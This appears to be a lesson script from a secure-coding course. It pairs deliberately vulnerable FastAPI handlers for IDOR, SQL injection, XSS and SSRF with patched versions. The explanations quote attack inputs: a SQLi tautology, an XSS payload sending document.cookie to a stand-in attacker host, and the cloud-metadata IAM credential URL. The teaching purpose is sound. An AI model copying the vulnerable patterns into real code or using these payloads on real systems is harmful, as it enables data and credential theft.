/* Extracted lesson script for track-1-appsec.html (strict CSP) */
const VULN_DIFFS = [
 {
 title: "OWASP #1: Broken Access Control / IDOR",
 why: "Authentication (`current_user`) only proves WHO is logged in. Without checking `row['owner_id'] == current_user.id`, Bob (`id=102`) can fetch Alice's private order `/orders/101`!",
 bad: `@app.get("/orders/{order_id}")
def get_order(order_id: int, user=Depends(get_current_user)):
 # BUG: Checks user is logged in, NEVER checks ownership!
 row = db.execute("SELECT * FROM orders WHERE id = ?", (order_id,)).fetchone()
 return dict(row)`,
 good: `@app.get("/orders/{order_id}")
def get_order(order_id: int, user=Depends(get_current_user)):
 row = db.execute("SELECT * FROM orders WHERE id = ?", (order_id,)).fetchone()
 if not row:
 raise HTTPException(404, "Not found")
 # PATCH: Enforce strict object-level ownership!
 if row["owner_id"] != user.id:
 raise HTTPException(403, "Forbidden: not your order")
 return dict(row)`
 },
 {
 title: "SQL Injection (SQLi via String Formatting)",
 why: "Python f-strings glue attacker SQL syntax (`' OR 1=1 --`) straight into the command tree. Parameterized placeholders (`?`) force the database driver to treat input strictly as inert text data!",
 bad: `@app.get("/notes/search")
def search_notes(q: str, user=Depends(get_current_user)):
 # BUG: f-string SQL concatenation! ?q=' OR 1=1-- dumps ALL users' notes!
 sql = f"SELECT * FROM notes WHERE owner_id = {user.id} AND title LIKE '%{q}%'"
 return db.execute(sql).fetchall()`,
 good: `@app.get("/notes/search")
def search_notes(q: str, user=Depends(get_current_user)):
 # PATCH: Parameterized query binds values safely outside SQL grammar!
 sql = "SELECT * FROM notes WHERE owner_id = ? AND title LIKE ?"
 return db.execute(sql, (user.id, f"%{q}%")).fetchall()`
 },
 {
 title: "Cross-Site Scripting (XSS via Unescaped HTML)",
 why: "Returning raw user strings inside `HTMLResponse` or `innerHTML` executes `<script>fetch('https://evil.tld/?c='+document.cookie)<\/script>` in every visitor's browser!",
 bad: `@app.get("/welcome", response_class=HTMLResponse)
def welcome(name: str):
 # BUG: Reflects unescaped URL param straight into browser HTML!
 return f"<h1>Welcome back, {name}!</h1>"`,
 good: `import html

@app.get("/welcome", response_class=HTMLResponse)
def welcome(name: str):
 # PATCH: HTML-escape (< becomes &lt;) OR use Jinja2 autoescape + CSP header!
 safe_name = html.escape(name, quote=True)
 return f"<h1>Welcome back, {safe_name}!</h1>"`
 },
 {
 title: "Server-Side Request Forgery (SSRF)",
 why: "Allowing users to pass arbitrary webhook/avatar URLs lets attackers pass `http://169.254.169.254/latest/meta-data/iam/` to steal your cloud server's temporary IAM credentials!",
 bad: `@app.post("/fetch-avatar")
def fetch_avatar(image_url: str):
 # BUG: Blindly fetches ANY internal or cloud-metadata URL!
 return requests.get(image_url, timeout=3).content`,
 good: `ALLOWED_HOSTS = {"images.unsplash.com", "cdn.mycompany.com"}

@app.post("/fetch-avatar")
def fetch_avatar(image_url: str):
 parsed = urllib.parse.urlparse(image_url)
 # PATCH: Strict HTTPS + hostname allowlist (blocks localhost & 169.254.169.254)
 if parsed.scheme != "https" or parsed.hostname not in ALLOWED_HOSTS:
 raise HTTPException(400, "Untrusted image host")
 return requests.get(image_url, timeout=3, allow_redirects=False).content`
 }
 ];

 function formatInlineCode(str) {
 const escaped = String(str || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
 return escaped.replace(/`([^`]+)`/g, "<code>$1</code>");
 }

 function showVulnDiff(idx, btn) {
 document.querySelectorAll(".playground-box .tab-btn").forEach(b => b.classList.remove("active"));
 if (btn) btn.classList.add("active");
 const v = VULN_DIFFS[idx];
 window.setLessonHtml(document.getElementById("appsec-diff-viewer"), `
 <h3 class="ls-mb-6">${v.title}</h3>
 <p class="ls-mb-12">${formatInlineCode(v.why)}</p>
 <div class="grid-2"><div class="code-wrap ls-m0 ls-border-red"><div class="code-header"><span class="ls-text-rose">VULNERABLE IMPLEMENTATION</span></div>
 <pre class="code-body">${v.bad.replace(/</g, "&lt;")}</pre>
 </div>
 <div class="code-wrap ls-m0 ls-border-green"><div class="code-header"><span class="ls-text-emerald">REMEDIATED IMPLEMENTATION</span></div>
 <pre class="code-body">${v.good.replace(/</g, "&lt;")}</pre>
 </div>
 </div>
 `);
 }

 initAcademyPage("track-1");
 showVulnDiff(0);
